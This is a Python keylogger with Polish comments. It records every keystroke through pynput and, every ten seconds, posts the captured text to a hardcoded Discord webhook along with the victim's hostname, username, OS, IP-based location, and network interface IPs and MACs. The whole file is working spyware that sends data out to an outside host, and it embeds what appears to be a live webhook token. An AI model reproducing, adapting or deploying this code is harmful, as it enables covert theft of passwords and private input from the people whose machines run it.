import os
import time
import threading
from pynput import keyboard
import requests
import sys
from datetime import datetime
import platform
import socket
import geocoder
import psutil

# === Ustawienia ===
WEBHOOK_URL = "https://discord.com/api/webhooks/1360942792540684438/8GkVbhnI8fPO6c8yeYN59KLuNAvCem_-50Bef334UkPn_gMrYMA0DWd3RxyliUPq6R8L"
SEND_INTERVAL = 10  # sekundy
RUN_DURATION = 300  # 5 minut (5 minut)
MAX_MESSAGE_LENGTH = 1900  # Maksymalna długość wiadomości Discorda
MAX_ENTRIES_PER_MESSAGE = 50  # Maksymalna liczba wpisów na jednej wiadomości

# === Ścieżka do pliku logów ===
log_file_path = os.path.join(os.path.expanduser("~"), "Documents", "keylog.txt")

# === Bufor naciśnięć ===
key_log = []
current_time = None
backspace_count = 0
log_lock = threading.Lock()
system_info_sent = False

def format_key(key):
    global backspace_count
    try:
        if key.char == '\b':
            backspace_count += 1
            return ""
        if ord(key.char) < 32 and key.char not in ("\n", "\t"):
            return ""
        return key.char
    except AttributeError:
        if key == keyboard.Key.space:
            return " "
        elif key == keyboard.Key.enter:
            return "\n"
        elif key == keyboard.Key.backspace:
            backspace_count += 1
            return ""
        elif key == keyboard.Key.tab:
            return "\t"
        else:
            key_name = getattr(key, "name", None) or str(key)
            return f" `[{key_name}]` "

def send_log():
    global key_log, backspace_count, system_info_sent
    while True:
        time.sleep(SEND_INTERVAL)
        with log_lock:
            if not key_log:
                continue
            batch = key_log[:MAX_ENTRIES_PER_MESSAGE]
            batch_len = len(batch)
            current_backspaces = backspace_count
        try:
            log_content = "".join(str(item) for item in batch)
            if current_backspaces > 0:
                log_content += f"\n__**[Key.backspace]**__ (kliknięto {current_backspaces} razy)"
            system_info = get_system_info() if not system_info_sent else ""
            full_payload_text = f"{system_info}\n\n{log_content}"

            if not full_payload_text.strip():
                with log_lock:
                    del key_log[:batch_len]
                    if backspace_count == current_backspaces:
                        backspace_count = 0
                continue
            
            chunks = [
                full_payload_text[i:i + MAX_MESSAGE_LENGTH]
                for i in range(0, len(full_payload_text), MAX_MESSAGE_LENGTH)
            ]
            all_sent = True
            for chunk in chunks:
                response = requests.post(WEBHOOK_URL, json={"content": chunk}, timeout=10)
                if response.status_code not in (200, 204):
                    print(f"Failed to send message: {response.status_code} - {response.text}")
                    all_sent = False
                    break
            if all_sent:
                with log_lock:
                    del key_log[:batch_len]
                    system_info_sent = True
                    if backspace_count == current_backspaces:
                        backspace_count = 0
        except requests.exceptions.RequestException as e:
            print(f"Request failed: {e}")
        except Exception as e:
            print(f"An error occurred: {e}")

def get_system_info():
    interfaces = psutil.net_if_addrs()
    ip_lines = []
    mac_lines = []
    gw_lines = []
    dns_lines = []
    af_link = getattr(psutil, "AF_LINK", None)
    for interface, addrs in interfaces.items():
        for addr in addrs:
            if addr.family == socket.AF_INET:
                ip_lines.append(f"Interface: {interface} | IP: {addr.address} | Mask: {addr.netmask}")
                gw_lines.append(f"Interface: {interface} | Candidate GW/IF IP: {addr.address}")
                dns_lines.append(f"Interface: {interface} | Candidate DNS/IF IP: {addr.address}")
                break
    for interface, addrs in interfaces.items():
        for addr in addrs:
            if af_link is not None and addr.family == af_link:
                mac_lines.append(f"Interface: {interface} | MAC: {addr.address}")
                break
    try:
        ip = socket.gethostbyname(socket.gethostname())
        location = geocoder.ip(ip)
        if location and location.ok and location.city and location.country:
            location_info = f"{location.city}, {location.country}"
        else:
            location_info = "Unknown / Local IP"
    except Exception as e:
        location_info = f"Error - {e}"
    ip_text = "\n".join(ip_lines) if ip_lines else "Brak"
    mac_text = "\n".join(mac_lines) if mac_lines else "Brak"
    gw_text = "\n".join(gw_lines) if gw_lines else "Brak"
    dns_text = "\n".join(dns_lines) if dns_lines else "Brak"
    return (
        "System Information:\n"
        f"- Hostname: {socket.gethostname()}\n"
        f"- OS Version: {platform.platform()}\n"
        f"- Compiler Version: {platform.python_compiler()}\n"
        f"- Current User: {os.getlogin()}\n"
        f"- Geographical Location: {location_info}\n"
        f"- IPv4:\n{ip_text}\n"
        f"- MAC:\n{mac_text}\n"
        f"- Gateway info:\n{gw_text}\n"
        f"- DNS info:\n{dns_text}\n"
    )

def on_press(key):
    with log_lock:
        try:
            key_log.append(format_key(key))
        except AttributeError:
            pass

def start_keylogger():
    print("Keylogger wystartował")  # Debug!
    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    sender_thread = threading.Thread(target=send_log, daemon=True)
    sender_thread.start()
    start_time = time.time()
    while time.time() - start_time < RUN_DURATION:
        time.sleep(1)
    listener.stop()
    print("Keylogger zakończył działanie.")
    sys.exit()

if __name__ == "__main__":
    start_keylogger()
